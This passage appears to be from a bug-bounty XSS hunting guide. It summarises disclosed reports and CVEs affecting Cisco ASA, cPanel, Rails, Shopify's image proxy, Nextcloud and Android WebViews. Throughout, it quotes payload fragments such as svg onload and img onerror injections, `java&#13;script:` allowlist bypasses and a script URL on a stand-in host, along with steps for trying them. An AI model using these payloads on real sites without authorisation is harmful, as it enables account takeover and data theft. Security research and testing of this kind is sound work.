- **Exposed products with public XSS CVEs.** Cisco ASA/FTD `SAMLResponse="><svg/onload=...>` posted to `/+webvpn+/index.html` or `/+CSCOE+/saml/sp/acs?tgname=a` (CVE-2020-3580, ~6 reports across DoD/MTN), cPanel `/cpanelwebcall/<img src=x onerror=...>` (CVE-2023-29489), WSO2 carbon `msgId` (CVE-2020-17453), Moodle (CVE-2022-35653), Palo Alto GlobalProtect (CVE-2025-0133), mdBook (CVE-2020-26297), swfupload/video-js/flowplayer/plupload SWFs (`readyFunction=`, `?config=http://x/test.js`), old sockjs `/sock/1/0/0/0/htmlfile?c=alert(1)//`, Akamai ARL `/7/0/33/1d/www.victim.com/` open proxy, Rendertron `/render/<url>`, lodash `perf/?build=` test pages, Swagger UI `config=`/`url=`. Fingerprint, then try the published payload; leftover vendor test pages (`/testenv.html/</pre><isindex ...>`) often have none of the app's protections.
- **Subdomain and bucket takeover as XSS.** A dangling S3 bucket serving a proxied Uberflip widget script on the H1 site (#1598347); starbucks script hosts; Zendesk/Hubspot dangling CNAMEs. List external script `src` hosts and check each resolves.
- **Hosted/third-party widgets copy-pasted across orgs.** `github-btn.html#&user=<h1>` (Algolia, Ubiquiti, WakaTime) and Atavist themes (`/search?search=`, `/category/`, `external_import.php?scripts=`) show up on many hosts; search for the same filename on the target.

### Mobile webviews and desktop shells

- **CSS sanitizers and `url()` rewriters miss escapes and `!important`.** A hex escape `u\72l(http://...)` in a profile bio slipped past the filter that proxied `url()` values (Chaturbate #745953), and `position: fixed !important` defeated Roundcube's rewrite of fixed to absolute positioning (#3590586). Use CSS escapes and `!important` on every property the sanitizer rewrites.
- **Control chars as character references inside the scheme.** `java&#13;script:` passed Rails' `allowed_uri?` because the check ran before entity decoding (Rails #3601655). Try `&#9;`, `&#10;`, `&#13;` and `&Tab;` inside `javascript:` for every URI allowlist.
- **A proxy that forwards two `Content-Type` headers.** An attacker-run server sent `image/png` plus `text/html`; the image proxy served the page as HTML, giving XSS on the proxy domain (Shopify oberlo-image-proxy #1267677). Point every image or file proxy at a server you control and vary the headers.
- **User-chosen names rendered by desktop clients.** Nextcloud's desktop client executed HTML from a group conversation name and user status in call notifications (#1711847, #1707977). Put a marker in names and statuses and look at the native client, not only the web UI.
- **WebView and in-app browsers are XSS targets.** Exported Android activities taking a URL or HTML (IRCCloud ImageViewerActivity #283063, SAMLAuthActivity #283058, Quora `-e html` #189793), deeplink parameters that load an attacker page into a webview with a JS interface (Grab #401793, Basecamp #1343300), reader modes that concatenate page `<title>` into a template (Brave #176065, #991713, referrer leak of the uuid key #1438028), UXSS via `window.open("javascript:...")` when `setSupportMultipleWindows` is off (Twitter #906433, CVE-2020-6506). A `javascript:` link in a feed entry (Brave Today #1184379), QR code (#1884042), MCP/OAuth server-supplied authorize URLs (Cloudflare use-mcp #3211031 RCE in a desktop client) and chat clients rendering HTML (Rocket.Chat desktop file read #724153, Nextcloud desktop notifications #1668028).
